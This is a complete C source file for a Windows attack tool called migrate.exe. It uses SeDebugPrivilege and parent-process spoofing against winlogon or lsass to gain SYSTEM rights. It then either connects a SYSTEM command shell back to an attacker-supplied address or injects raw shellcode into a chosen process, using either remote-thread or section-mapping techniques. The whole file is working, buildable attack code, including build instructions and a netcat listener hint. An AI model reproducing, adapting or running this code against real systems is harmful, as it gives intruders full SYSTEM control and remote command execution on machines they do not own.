/*
 * migrate.c - SeDebugPrivilege -> SYSTEM shell / shellcode injection helper (Windows x64)
 *
 * Modes:
 *
 *   1) SYSTEM reverse shell (recommended, works from any remote shell/C2):
 *        migrate.exe --reverse <ip:port> [--parent <name>]
 *
 *      Stage 1 (you, running as alaading with SeDebugPrivilege):
 *        - enables SeDebugPrivilege
 *        - opens a SYSTEM process (winlogon.exe) with PROCESS_CREATE_PROCESS
 *        - spawns THIS SAME EXE as a child of winlogon using
 *          PROC_THREAD_ATTRIBUTE_PARENT_PROCESS -> child inherits winlogon's
 *          SYSTEM token (works with SeDebug alone, no admin/TOKEN_DUPLICATE)
 *        - passes "--stage2 <ip> <port>" on the command line
 *
 *      Stage 2 (running as SYSTEM, child of winlogon):
 *        - connects a TCP socket back to <ip:port>
 *        - spawns cmd.exe with the socket as its stdio (normal handle
 *          inheritance: now the stage-2 process is the caller)
 *        - you get an interactive "nt authority\system" cmd over the socket
 *
 *   2) SYSTEM cmd in a new console window (interactive desktop/RDP only):
 *        migrate.exe [--parent <name>] [--cmd "<command>"]
 *
 *      Spawns cmd.exe (or the given command) as a child of winlogon with
 *      CREATE_NEW_CONSOLE. It runs as SYSTEM. Visible only on the target's
 *      interactive desktop (WinSta0\Default).
 *
 *   3) Classic "migrate" via shellcode injection:
 *        migrate.exe <pid|process_name> <shellcode.bin> [--section] [--kill]
 *
 *      Injects raw shellcode into the target process and starts a remote
 *      thread. Code runs with the target process's token (inject into a
 *      SYSTEM process -> SYSTEM). --kill terminates this process afterwards.
 *
 * Build (Linux):
 *   x86_64-w64-mingw32-gcc -O2 -Wno-cast-function-type -o migrate.exe migrate.c -lws2_32
 *
 * Notes:
 *   - You do NOT need to be in Administrators. SeDebugPrivilege must be present
 *     in the token (it is enabled here via AdjustTokenPrivileges).
 *   - Because PROC_THREAD_ATTRIBUTE_PARENT_PROCESS inherits handles from the
 *     spoofed parent (winlogon), you cannot pass your own pipe handles to the
 *     SYSTEM child. That is why the reverse mode spawns a stage-2 copy of
 *     this exe which creates its own socket/cmd connection.
 *   - Target/parent candidates: winlogon.exe, services.exe, spoolsv.exe,
 *     lsass.exe. Pick --parent if needed.
 *   - PPL/protected processes cannot be opened even with SeDebug.
 */

#define _WIN32_WINNT 0x0601
#define WIN32_LEAN_AND_MEAN

#include <winsock2.h>
#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>

#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS ((NTSTATUS)0x00000000L)
#endif

/* ------------------------------------------------------------------------- */
/* ntdll section-mapping prototypes (for --section)                          */
/* ------------------------------------------------------------------------- */

typedef NTSTATUS (NTAPI *fnNtCreateSection)(
    PHANDLE SectionHandle,
    ACCESS_MASK DesiredAccess,
    PVOID ObjectAttributes,
    PLARGE_INTEGER MaximumSize,
    ULONG SectionPageProtection,
    ULONG AllocationAttributes,
    HANDLE FileHandle
);

typedef NTSTATUS (NTAPI *fnNtMapViewOfSection)(
    HANDLE SectionHandle,
    HANDLE ProcessHandle,
    PVOID *BaseAddress,
    ULONG_PTR ZeroBits,
    SIZE_T CommitSize,
    PLARGE_INTEGER SectionOffset,
    PSIZE_T ViewSize,
    DWORD InheritDisposition,
    ULONG AllocationType,
    ULONG Win32Protect
);

typedef NTSTATUS (NTAPI *fnNtUnmapViewOfSection)(
    HANDLE ProcessHandle,
    PVOID BaseAddress
);

/* ------------------------------------------------------------------------- */
/* Common helpers                                                            */
/* ------------------------------------------------------------------------- */

static void usage(const char *prog)
{
    printf("Usage:\n");
    printf("  %s --reverse <ip:port> [--parent <name>]\n", prog);
    printf("      -> spawn a SYSTEM cmd shell that connects back to <ip:port>\n");
    printf("         (start listener first: rlwrap nc -lvnp <port>)\n");
    printf("  %s [--parent <name>] [--cmd \"<command>\"]\n", prog);
    printf("      -> spawn cmd.exe (or command) as SYSTEM in a new console window\n");
    printf("  %s <pid|process_name> <shellcode.bin> [--section] [--kill]\n", prog);
    printf("      -> inject raw shellcode into target (classic migrate)\n");
    printf("\nOptions:\n");
    printf("  --parent <name>   SYSTEM process used as spoofed parent (default winlogon.exe)\n");
    printf("  --cmd <command>   command line for the new-console SYSTEM process\n");
    printf("  --section         inject via NtCreateSection/NtMapViewOfSection\n");
    printf("  --kill            terminate this process after successful injection\n");
}

static void print_winerror(const char *what, DWORD err)
{
    LPSTR msg = NULL;

    if (FormatMessageA(FORMAT_MESSAGE_ALLOCATE_BUFFER | FORMAT_MESSAGE_FROM_SYSTEM |
                       FORMAT_MESSAGE_IGNORE_INSERTS,
                       NULL, err, MAKELANGID(LANG_NEUTRAL, SUBLANG_DEFAULT),
                       (LPSTR)&msg, 0, NULL) && msg) {
        size_t n = strlen(msg);
        while (n > 0 && (msg[n - 1] == '\n' || msg[n - 1] == '\r')) {
            msg[--n] = '\0';
        }
        printf("[!] %s failed: %lu (%s)\n", what, (unsigned long)err, msg);
        LocalFree(msg);
    } else {
        printf("[!] %s failed: %lu\n", what, (unsigned long)err);
    }
}

static int enable_debug_privilege(void)
{
    HANDLE hToken = NULL;
    LUID luid;
    TOKEN_PRIVILEGES tp;
    BOOL ok;
    DWORD err;

    if (!OpenProcessToken(GetCurrentProcess(),
                          TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) {
        print_winerror("OpenProcessToken", GetLastError());
        return 0;
    }

    if (!LookupPrivilegeValueA(NULL, SE_DEBUG_NAME, &luid)) {
        print_winerror("LookupPrivilegeValue(SeDebugPrivilege)", GetLastError());
        CloseHandle(hToken);
        return 0;
    }

    ZeroMemory(&tp, sizeof(tp));
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    SetLastError(0);
    ok = AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL);
    err = GetLastError();
    CloseHandle(hToken);

    if (!ok) {
        print_winerror("AdjustTokenPrivileges", err);
        return 0;
    }
    if (err == ERROR_NOT_ALL_ASSIGNED) {
        printf("[!] SeDebugPrivilege is NOT held by this token (ERROR_NOT_ALL_ASSIGNED)\n");
        return 0;
    }

    printf("[+] SeDebugPrivilege enabled in current process token\n");
    return 1;
}

static DWORD find_pid_by_name(const char *name)
{
    DWORD pid = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    PROCESSENTRY32 pe;

    if (snap == INVALID_HANDLE_VALUE) {
        return 0;
    }

    pe.dwSize = sizeof(pe);
    if (Process32First(snap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, name) == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32Next(snap, &pe));
    }

    CloseHandle(snap);
    return pid;
}

static unsigned char *read_file_all(const char *path, SIZE_T *out_len)
{
    FILE *f = fopen(path, "rb");
    long sz;
    unsigned char *buf;

    if (!f) {
        printf("[!] cannot open shellcode file: %s\n", path);
        return NULL;
    }

    if (fseek(f, 0, SEEK_END) != 0) {
        fclose(f);
        return NULL;
    }
    sz = ftell(f);
    if (sz <= 0) {
        fclose(f);
        printf("[!] empty or invalid file: %s\n", path);
        return NULL;
    }
    rewind(f);

    buf = (unsigned char *)malloc((size_t)sz);
    if (!buf) {
        fclose(f);
        printf("[!] malloc failed\n");
        return NULL;
    }

    if (fread(buf, 1, (size_t)sz, f) != (size_t)sz) {
        fclose(f);
        free(buf);
        printf("[!] fread failed\n");
        return NULL;
    }

    fclose(f);
    *out_len = (SIZE_T)sz;
    return buf;
}

/* ------------------------------------------------------------------------- */
/* Open a SYSTEM parent process (SeDebugPrivilege bypasses its DACL)          */
/* ------------------------------------------------------------------------- */

static char g_parent_chosen[128];

static HANDLE open_system_parent(const char *parent_name, DWORD *out_pid)
{
    static const char *fallback[] = {
        "winlogon.exe", "services.exe", "spoolsv.exe", "lsass.exe", NULL
    };
    const char *names[8];
    int nnames = 0;
    int i;

    if (parent_name && parent_name[0]) {
        names[nnames++] = parent_name;
    }
    for (i = 0; fallback[i] && nnames < 8; i++) {
        if (parent_name && _stricmp(parent_name, fallback[i]) == 0) {
            continue;
        }
        names[nnames++] = fallback[i];
    }

    for (i = 0; i < nnames; i++) {
        DWORD pid = find_pid_by_name(names[i]);
        HANDLE h;

        if (!pid) {
            continue;
        }

        h = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, pid);
        if (!h) {
            h = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
        }
        if (h) {
            strncpy(g_parent_chosen, names[i], sizeof(g_parent_chosen) - 1);
            g_parent_chosen[sizeof(g_parent_chosen) - 1] = '\0';
            if (out_pid) {
                *out_pid = pid;
            }
            return h;
        }
    }

    return NULL;
}

/*
 * Create a process with PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = hParent.
 *
 * Per Microsoft docs, the child inherits from the specified parent:
 *   handles, device map, affinity, priority, quotas, process token, job object.
 * That is why bInheritHandles is FALSE here and we do NOT pass our own
 * pipe/std handles -- they would not be inherited.
 */
static int create_process_with_parent(HANDLE hParent, LPCWSTR cmdline_in,
                                      BOOL inherit_handles, DWORD flags,
                                      PROCESS_INFORMATION *pi)
{
    SIZE_T attrSize = 0;
    LPPROC_THREAD_ATTRIBUTE_LIST attrList = NULL;
    STARTUPINFOEXW si;
    WCHAR cmdline[4096];
    BOOL ok;

    wcsncpy(cmdline, cmdline_in, 4095);
    cmdline[4095] = L'\0';

    InitializeProcThreadAttributeList(NULL, 1, 0, &attrSize);
    if (attrSize == 0) {
        printf("[!] InitializeProcThreadAttributeList size query failed\n");
        return 0;
    }

    attrList = (LPPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(
        GetProcessHeap(), HEAP_ZERO_MEMORY, attrSize);
    if (!attrList) {
        printf("[!] HeapAlloc failed\n");
        return 0;
    }

    if (!InitializeProcThreadAttributeList(attrList, 1, 0, &attrSize)) {
        print_winerror("InitializeProcThreadAttributeList", GetLastError());
        HeapFree(GetProcessHeap(), 0, attrList);
        return 0;
    }

    if (!UpdateProcThreadAttribute(attrList, 0,
                                   PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
                                   &hParent, sizeof(hParent), NULL, NULL)) {
        print_winerror("UpdateProcThreadAttribute", GetLastError());
        DeleteProcThreadAttributeList(attrList);
        HeapFree(GetProcessHeap(), 0, attrList);
        return 0;
    }

    ZeroMemory(&si, sizeof(si));
    si.StartupInfo.cb = sizeof(STARTUPINFOEXW);
    si.lpAttributeList = attrList;

    if (flags & CREATE_NEW_CONSOLE) {
        /* Make the new console appear on the normal interactive desktop */
        si.StartupInfo.lpDesktop = (LPWSTR)L"WinSta0\\Default";
    }

    ZeroMemory(pi, sizeof(*pi));
    ok = CreateProcessW(NULL, cmdline, NULL, NULL, inherit_handles,
                        flags, NULL, NULL, (LPSTARTUPINFOW)&si, pi);

    if (!ok) {
        print_winerror("CreateProcessW(parent spoof)", GetLastError());
    }

    DeleteProcThreadAttributeList(attrList);
    HeapFree(GetProcessHeap(), 0, attrList);
    return ok ? 1 : 0;
}

/* ------------------------------------------------------------------------- */
/* Stage 2: running as SYSTEM (child of winlogon) -- reverse shell           */
/* ------------------------------------------------------------------------- */

static SOCKET connect_socket(const char *host, int port, int attempts)
{
    WSADATA wsa;
    struct sockaddr_in addr;
    int i;

    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        return INVALID_SOCKET;
    }

    ZeroMemory(&addr, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons((u_short)port);
    addr.sin_addr.s_addr = inet_addr(host);
    if (addr.sin_addr.s_addr == INADDR_NONE) {
        WSACleanup();
        return INVALID_SOCKET;
    }

    for (i = 0; i < attempts; i++) {
        SOCKET s = WSASocketA(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);
        if (s != INVALID_SOCKET) {
            if (connect(s, (struct sockaddr *)&addr, sizeof(addr)) == 0) {
                return s;
            }
            closesocket(s);
        }
        Sleep(200);
    }

    WSACleanup();
    return INVALID_SOCKET;
}

static int send_all(SOCKET s, const char *buf, int len)
{
    int sent = 0;
    while (sent < len) {
        int r = send(s, buf + sent, len - sent, 0);
        if (r <= 0) {
            return 0;
        }
        sent += r;
    }
    return 1;
}

static int recv_line(SOCKET s, char *line, int maxlen)
{
    int len = 0;
    char c;

    for (;;) {
        int r = recv(s, &c, 1, 0);
        if (r <= 0) {
            return -1;
        }
        if (c == '\r') {
            continue;
        }
        if (c == '\n') {
            break;
        }
        if (len < maxlen - 1) {
            line[len++] = c;
        }
    }
    line[len] = '\0';
    return len;
}

static void handle_cd_cmd(const char *line, SOCKET s)
{
    const char *p = line + 2;
    char path[1024];
    char cwd[1024];
    size_t len;
    const char *err = "The system cannot find the path specified.\r\n";

    while (*p == ' ' || *p == '\t') {
        p++;
    }
    if (p[0] == '/' && (p[1] == 'd' || p[1] == 'D') &&
        (p[2] == ' ' || p[2] == '\t')) {
        p += 2;
        while (*p == ' ' || *p == '\t') {
            p++;
        }
    }

    if (*p == '\0') {
        if (GetCurrentDirectoryA((DWORD)sizeof(cwd), cwd) == 0) {
            strcpy(cwd, "C:\\");
        }
        send_all(s, cwd, (int)strlen(cwd));
        send_all(s, "\r\n", 2);
        return;
    }

    strncpy(path, p, sizeof(path) - 1);
    path[sizeof(path) - 1] = '\0';
    len = strlen(path);
    while (len > 0 && (path[len - 1] == ' ' || path[len - 1] == '\t')) {
        path[--len] = '\0';
    }
    if (len >= 2 && path[0] == '"' && path[len - 1] == '"') {
        memmove(path, path + 1, len - 2);
        path[len - 2] = '\0';
    }

    if (!SetCurrentDirectoryA(path)) {
        send_all(s, err, (int)strlen(err));
    }
}

/*
 * Execute one command line as SYSTEM.
 *
 * We write the command to a temp .bat and let cmd.exe do its own output
 * redirection ("bat > out 2>&1"), then send the file contents over the
 * socket and delete the temp files. This relies only on cmd's own
 * redirection (which is known to work in this SYSTEM context) and not on
 * inherited stdio pipes being passed down to child commands.
 */
static void run_cmd_line(SOCKET s, const char *line)
{
    char batA[512];
    char outA[512];
    char cmdA[8192];
    WCHAR cmdlineW[8192];
    HANDLE hBat = INVALID_HANDLE_VALUE;
    HANDLE hOut = INVALID_HANDLE_VALUE;
    DWORD written = 0, n = 0;
    char fileBuf[8192];
    PROCESS_INFORMATION pi;
    STARTUPINFOW si;
    const char *errmsg = "[-] failed to execute command\r\n";
    DWORD pid = GetCurrentProcessId();

    snprintf(batA, sizeof(batA), "C:\\Windows\\Temp\\ax_cmd_%lu.bat",
             (unsigned long)pid);
    snprintf(outA, sizeof(outA), "C:\\Windows\\Temp\\ax_out_%lu.tmp",
             (unsigned long)pid);

    hBat = CreateFileA(batA, GENERIC_WRITE, FILE_SHARE_READ,
                       NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hBat == INVALID_HANDLE_VALUE) {
        send_all(s, errmsg, (int)strlen(errmsg));
        return;
    }
    WriteFile(hBat, "@echo off\r\n", 11, &written, NULL);
    WriteFile(hBat, line, (DWORD)strlen(line), &written, NULL);
    WriteFile(hBat, "\r\n", 2, &written, NULL);
    CloseHandle(hBat);

    DeleteFileA(outA);

    snprintf(cmdA, sizeof(cmdA),
             "C:\\Windows\\System32\\cmd.exe /d /s /c \"%s > %s 2>&1\"",
             batA, outA);

    if (MultiByteToWideChar(CP_ACP, 0, cmdA, -1, cmdlineW, 8192) == 0) {
        DeleteFileA(batA);
        send_all(s, errmsg, (int)strlen(errmsg));
        return;
    }

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));

    if (!CreateProcessW(NULL, cmdlineW, NULL, NULL, FALSE, CREATE_NO_WINDOW,
                        NULL, NULL, &si, &pi)) {
        DeleteFileA(batA);
        send_all(s, errmsg, (int)strlen(errmsg));
        return;
    }

    WaitForSingleObject(pi.hProcess, INFINITE);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    hOut = CreateFileA(outA, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                       NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hOut != INVALID_HANDLE_VALUE) {
        for (;;) {
            if (!ReadFile(hOut, fileBuf, (DWORD)sizeof(fileBuf), &n, NULL) || n == 0) {
                break;
            }
            if (!send_all(s, fileBuf, (int)n)) {
                break;
            }
        }
        CloseHandle(hOut);
    }

    DeleteFileA(outA);
    DeleteFileA(batA);
}

/*
 * Stage 2 runs as SYSTEM. It reads command lines from the socket, runs each
 * one through cmd.exe and returns the captured output.
 */
static int run_stage2(const char *host, int port)
{
    SOCKET s;
    char line[4096];
    char cwd[1024];
    char prompt[1200];
    int plen;

    s = connect_socket(host, port, 50);
    if (s == INVALID_SOCKET) {
        return 0;
    }

    /* Do not leak the socket into the per-command cmd.exe children */
    SetHandleInformation((HANDLE)s, HANDLE_FLAG_INHERIT, 0);

    SetCurrentDirectoryA("C:\\Windows\\System32");

    for (;;) {
        if (GetCurrentDirectoryA((DWORD)sizeof(cwd), cwd) == 0) {
            strcpy(cwd, "C:\\Windows\\System32");
        }
        plen = snprintf(prompt, sizeof(prompt), "%s> ", cwd);
        if (plen <= 0) {
            plen = 0;
        }
        if (!send_all(s, prompt, plen)) {
            break;
        }

        if (recv_line(s, line, (int)sizeof(line)) < 0) {
            break;
        }
        if (line[0] == '\0') {
            continue;
        }
        if (_stricmp(line, "exit") == 0 || _stricmp(line, "quit") == 0) {
            break;
        }

        if (_strnicmp(line, "cd", 2) == 0 &&
            (line[2] == '\0' || line[2] == ' ' || line[2] == '\t')) {
            handle_cd_cmd(line, s);
            continue;
        }

        run_cmd_line(s, line);
    }

    closesocket(s);
    WSACleanup();
    return 1;
}

/* ------------------------------------------------------------------------- */
/* Stage 1: spawn this same EXE as SYSTEM (parent = winlogon) for --reverse  */
/* ------------------------------------------------------------------------- */

static int spawn_system_reverse(const char *parent_name, const char *host, int port)
{
    char selfPath[4096];
    char cmdA[4096];
    WCHAR cmdlineW[4096];
    HANDLE hParent;
    DWORD parentPid = 0;
    PROCESS_INFORMATION pi;

    if (GetModuleFileNameA(NULL, selfPath, (DWORD)sizeof(selfPath)) == 0) {
        printf("[!] GetModuleFileNameA failed: %lu\n", (unsigned long)GetLastError());
        return 0;
    }

    snprintf(cmdA, sizeof(cmdA), "\"%s\" --stage2 %s %d", selfPath, host, port);
    if (MultiByteToWideChar(CP_ACP, 0, cmdA, -1, cmdlineW, 4096) == 0) {
        printf("[!] MultiByteToWideChar failed\n");
        return 0;
    }

    hParent = open_system_parent(parent_name, &parentPid);
    if (!hParent) {
        printf("[-] could not open a SYSTEM parent process (SeDebug enabled?)\n");
        print_winerror("OpenProcess", GetLastError());
        return 0;
    }
    printf("[+] parent process: %s (pid %lu)\n", g_parent_chosen, (unsigned long)parentPid);

    /* Launch ourselves (stage 2) as child of the SYSTEM parent */
    if (!create_process_with_parent(hParent,
                                    cmdlineW,
                                    FALSE,
                                    EXTENDED_STARTUPINFO_PRESENT | CREATE_NO_WINDOW,
                                    &pi)) {
        CloseHandle(hParent);
        return 0;
    }

    printf("[+] SYSTEM stage launched: PID=%lu TID=%lu\n",
           (unsigned long)pi.dwProcessId, (unsigned long)pi.dwThreadId);
    printf("[*] reverse shell will connect to %s:%d\n", host, port);
    printf("[*] start your listener:  rlwrap nc -lvnp %d\n", port);
    fflush(stdout);

    Sleep(300);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    CloseHandle(hParent);
    return 1;
}

/* ------------------------------------------------------------------------- */
/* Direct mode: SYSTEM cmd in a new console (interactive desktop only)        */
/* ------------------------------------------------------------------------- */

static int spawn_system_direct(const char *parent_name, const char *cmd_opt)
{
    WCHAR cmdlineW[4096];
    HANDLE hParent;
    DWORD parentPid = 0;
    PROCESS_INFORMATION pi;

    if (cmd_opt && cmd_opt[0]) {
        if (MultiByteToWideChar(CP_ACP, 0, cmd_opt, -1, cmdlineW, 4096) == 0) {
            printf("[!] MultiByteToWideChar failed\n");
            return 0;
        }
    } else {
        wcscpy(cmdlineW, L"C:\\Windows\\System32\\cmd.exe");
    }

    hParent = open_system_parent(parent_name, &parentPid);
    if (!hParent) {
        printf("[-] could not open a SYSTEM parent process (SeDebug enabled?)\n");
        print_winerror("OpenProcess", GetLastError());
        return 0;
    }
    printf("[+] parent process: %s (pid %lu)\n", g_parent_chosen, (unsigned long)parentPid);

    if (!create_process_with_parent(hParent,
                                    cmdlineW,
                                    FALSE,
                                    EXTENDED_STARTUPINFO_PRESENT | CREATE_NEW_CONSOLE,
                                    &pi)) {
        CloseHandle(hParent);
        return 0;
    }

    printf("[+] spawned SYSTEM process: PID=%lu TID=%lu (new console window)\n",
           (unsigned long)pi.dwProcessId, (unsigned long)pi.dwThreadId);
    printf("[*] If you are on a remote/headless shell you won't see the window; use --reverse <ip:port>\n");
    fflush(stdout);

    WaitForSingleObject(pi.hProcess, INFINITE);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    CloseHandle(hParent);
    return 1;
}

/* ------------------------------------------------------------------------- */
/* Shellcode injection ("migrate") mode                                      */
/* ------------------------------------------------------------------------- */

static int inject_virtualalloc(HANDLE hProc, const unsigned char *sc, SIZE_T size)
{
    LPVOID remote;
    SIZE_T written = 0;
    HANDLE hThread;

    remote = VirtualAllocEx(hProc, NULL, size, MEM_COMMIT | MEM_RESERVE,
                            PAGE_EXECUTE_READWRITE);
    if (!remote) {
        print_winerror("VirtualAllocEx", GetLastError());
        return 0;
    }

    if (!WriteProcessMemory(hProc, remote, sc, size, &written) || written != size) {
        print_winerror("WriteProcessMemory", GetLastError());
        return 0;
    }

    FlushInstructionCache(hProc, remote, size);

    hThread = CreateRemoteThread(hProc, NULL, 0,
                                 (LPTHREAD_START_ROUTINE)remote, NULL, 0, NULL);
    if (!hThread) {
        print_winerror("CreateRemoteThread", GetLastError());
        return 0;
    }

    printf("[+] VirtualAllocEx: remote=0x%p thread=0x%p\n",
           remote, (void *)hThread);

    WaitForSingleObject(hThread, 500);
    CloseHandle(hThread);
    return 1;
}

static int inject_section(HANDLE hProc, const unsigned char *sc, SIZE_T size)
{
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    fnNtCreateSection NtCreateSection;
    fnNtMapViewOfSection NtMapViewOfSection;
    fnNtUnmapViewOfSection NtUnmapViewOfSection;
    HANDLE hSection = NULL;
    LARGE_INTEGER maxSize;
    PVOID localBase = NULL;
    PVOID remoteBase = NULL;
    SIZE_T viewSize;
    NTSTATUS st;
    HANDLE hThread;

    if (!ntdll) {
        printf("[!] ntdll.dll not found\n");
        return 0;
    }

    NtCreateSection = (fnNtCreateSection)GetProcAddress(ntdll, "NtCreateSection");
    NtMapViewOfSection = (fnNtMapViewOfSection)GetProcAddress(ntdll, "NtMapViewOfSection");
    NtUnmapViewOfSection = (fnNtUnmapViewOfSection)GetProcAddress(ntdll, "NtUnmapViewOfSection");

    if (!NtCreateSection || !NtMapViewOfSection || !NtUnmapViewOfSection) {
        printf("[!] failed to resolve ntdll section functions\n");
        return 0;
    }

    maxSize.QuadPart = (LONGLONG)size;
    st = NtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL, &maxSize,
                         PAGE_EXECUTE_READWRITE, SEC_COMMIT, NULL);
    if (st != STATUS_SUCCESS) {
        printf("[!] NtCreateSection failed: 0x%08lx\n", (unsigned long)st);
        return 0;
    }

    viewSize = size;
    st = NtMapViewOfSection(hSection, GetCurrentProcess(), &localBase,
                            0, 0, NULL, &viewSize, 2 /* ViewUnmap */,
                            0, PAGE_READWRITE);
    if (st != STATUS_SUCCESS) {
        printf("[!] NtMapViewOfSection(local) failed: 0x%08lx\n", (unsigned long)st);
        CloseHandle(hSection);
        return 0;
    }

    memcpy(localBase, sc, size);
    NtUnmapViewOfSection(GetCurrentProcess(), localBase);

    viewSize = size;
    st = NtMapViewOfSection(hSection, hProc, &remoteBase,
                            0, 0, NULL, &viewSize, 2 /* ViewUnmap */,
                            0, PAGE_EXECUTE_READWRITE);
    if (st != STATUS_SUCCESS) {
        printf("[!] NtMapViewOfSection(remote) failed: 0x%08lx\n", (unsigned long)st);
        CloseHandle(hSection);
        return 0;
    }

    CloseHandle(hSection);

    hThread = CreateRemoteThread(hProc, NULL, 0,
                                 (LPTHREAD_START_ROUTINE)remoteBase, NULL, 0, NULL);
    if (!hThread) {
        print_winerror("CreateRemoteThread", GetLastError());
        return 0;
    }

    printf("[+] Section mapping: remote=0x%p thread=0x%p\n",
           remoteBase, (void *)hThread);

    WaitForSingleObject(hThread, 500);
    CloseHandle(hThread);
    return 1;
}

/* ------------------------------------------------------------------------- */
/* main                                                                      */
/* ------------------------------------------------------------------------- */

int main(int argc, char **argv)
{
    const char *pos[4];
    int npos = 0;
    int use_system = 0;
    int use_section = 0;
    int kill_after = 0;
    const char *parent = NULL;
    const char *cmdline_opt = NULL;
    char rev_host[256];
    int rev_port = 0;
    int have_reverse = 0;
    int i;

    rev_host[0] = '\0';

    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--stage2") == 0) {
            if (i + 2 >= argc) {
                printf("[-] --stage2 requires <ip> <port>\n");
                return 1;
            }
            return run_stage2(argv[i + 1], atoi(argv[i + 2])) ? 0 : 1;
        } else if (strcmp(argv[i], "--reverse") == 0) {
            const char *arg;
            const char *colon;
            size_t hl;

            if (i + 1 >= argc) {
                printf("[-] --reverse requires <ip:port>\n");
                return 1;
            }
            arg = argv[++i];
            colon = strrchr(arg, ':');
            if (!colon) {
                printf("[-] --reverse expects <ip:port>\n");
                return 1;
            }
            hl = (size_t)(colon - arg);
            if (hl >= sizeof(rev_host)) {
                hl = sizeof(rev_host) - 1;
            }
            memcpy(rev_host, arg, hl);
            rev_host[hl] = '\0';
            rev_port = atoi(colon + 1);
            if (rev_port < 1 || rev_port > 65535) {
                printf("[-] invalid reverse port\n");
                return 1;
            }
            have_reverse = 1;
        } else if (strcmp(argv[i], "--system") == 0) {
            use_system = 1;
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage(argv[0]);
            return 0;
        } else if (strcmp(argv[i], "--kill") == 0 || strcmp(argv[i], "-k") == 0) {
            kill_after = 1;
        } else if (strcmp(argv[i], "--section") == 0 || strcmp(argv[i], "-s") == 0) {
            use_section = 1;
        } else if (strcmp(argv[i], "--parent") == 0) {
            if (i + 1 < argc) {
                parent = argv[++i];
            }
        } else if (strcmp(argv[i], "--cmd") == 0) {
            if (i + 1 < argc) {
                cmdline_opt = argv[++i];
            }
        } else if (strcmp(argv[i], "system") == 0 && npos == 0 && !use_system) {
            use_system = 1;
        } else if (npos < 4) {
            pos[npos++] = argv[i];
        } else {
            printf("[-] unexpected argument: %s\n", argv[i]);
            return 1;
        }
    }

    if (have_reverse) {
        enable_debug_privilege();
        return spawn_system_reverse(parent, rev_host, rev_port) ? 0 : 1;
    }

    /* Default / "system" mode: spawn SYSTEM process in a new console */
    if (use_system || npos == 0) {
        enable_debug_privilege();
        return spawn_system_direct(parent, cmdline_opt) ? 0 : 1;
    }

    /* Injection / migrate mode: <target> <shellcode.bin> */
    if (npos < 2) {
        usage(argv[0]);
        return 1;
    }

    {
        const char *target = pos[0];
        const char *scpath = pos[1];
        DWORD pid = 0;
        char *end = NULL;
        unsigned long v = strtoul(target, &end, 10);
        SIZE_T scSize = 0;
        unsigned char *sc;
        HANDLE hProc;
        BOOL selfWow = FALSE, targetWow = FALSE;
        int ok;

        if (end && *end == '\0' && v > 0 && v <= 0xFFFFFFFFUL) {
            pid = (DWORD)v;
        } else {
            pid = find_pid_by_name(target);
        }

        if (!pid) {
            printf("[-] target process not found: %s\n", target);
            return 1;
        }
        printf("[*] target pid: %lu (%s)\n", (unsigned long)pid, target);

        sc = read_file_all(scpath, &scSize);
        if (!sc) {
            return 1;
        }
        printf("[*] shellcode: %s (%llu bytes)\n", scpath,
               (unsigned long long)scSize);

        enable_debug_privilege();

        hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
        if (!hProc) {
            DWORD e = GetLastError();
            printf("[!] OpenProcess(PROCESS_ALL_ACCESS) failed: %lu; trying minimal rights\n",
                   (unsigned long)e);
            hProc = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION |
                                PROCESS_VM_WRITE | PROCESS_VM_READ |
                                PROCESS_QUERY_INFORMATION, FALSE, pid);
        }
        if (!hProc) {
            print_winerror("OpenProcess", GetLastError());
            free(sc);
            return 1;
        }

        IsWow64Process(GetCurrentProcess(), &selfWow);
        if (!IsWow64Process(hProc, &targetWow)) {
            targetWow = FALSE;
        }
        if (selfWow != targetWow) {
            printf("[!] WARNING: target WOW64=%d vs current process WOW64=%d; "
                   "make sure the shellcode architecture matches the target\n",
                   (int)targetWow, (int)selfWow);
        }

        ok = use_section
                 ? inject_section(hProc, sc, scSize)
                 : inject_virtualalloc(hProc, sc, scSize);

        CloseHandle(hProc);
        free(sc);

        if (!ok) {
            printf("[-] injection failed\n");
            return 1;
        }

        printf("[+] injection succeeded: code is running in PID %lu (%s)\n",
               (unsigned long)pid, target);

        if (kill_after) {
            printf("[*] migration complete; terminating this process in 2s...\n");
            fflush(stdout);
            Sleep(2000);
            TerminateProcess(GetCurrentProcess(), 0);
        }
    }

    return 0;
}
